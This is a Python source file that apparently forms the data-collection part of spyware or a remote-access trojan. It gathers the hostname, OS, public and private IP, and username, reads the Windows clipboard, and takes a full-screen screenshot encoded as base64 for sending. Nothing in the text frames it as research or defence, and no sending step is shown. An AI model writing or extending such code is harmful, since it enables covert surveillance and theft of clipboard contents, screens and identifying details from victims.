import os
import socket
import platform
import requests
import base64
from io import BytesIO
from datetime import datetime

# Try to import win32clipboard, skip if not available
try:
    import win32clipboard
    HAS_WIN32 = True
except ImportError:
    HAS_WIN32 = False
    print("Warning: pywin32 not available, clipboard functions disabled")

# Try to import PIL for screenshots, skip if not available
try:
    from PIL import ImageGrab
    HAS_PIL = True
except ImportError:
    HAS_PIL = False
    print("Warning: Pillow not available, screenshot functions disabled")

def get_public_ip():
    """Get public IP address"""
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text
    except:
        return "Unknown"

def get_private_ip():
    """Get private IP address"""
    try:
        hostname = socket.gethostname()
        return socket.gethostbyname(hostname)
    except:
        return "Unknown"

def collect_system_info():
    """Collect comprehensive system information"""
    return {
        'hostname': platform.node(),
        'os_version': f"{platform.system()} {platform.release()}",
        'public_ip': get_public_ip(),
        'private_ip': get_private_ip(),
        'username': os.getlogin(),
        'architecture': platform.machine(),
        'processor': platform.processor(),
        'timestamp': datetime.now().isoformat()
    }

def get_clipboard():
    """Get clipboard contents"""
    if not HAS_WIN32:
        return None
    try:
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData()
        win32clipboard.CloseClipboard()
        return data
    except:
        return None

def take_screenshot():
    """Take screenshot and return base64"""
    if not HAS_PIL:
        return None
    try:
        screenshot = ImageGrab.grab()
        buffered = BytesIO()
        screenshot.save(buffered, format="PNG")
        return base64.b64encode(buffered.getvalue()).decode()
    except Exception as e:
        print(f"Screenshot error: {e}")
        return None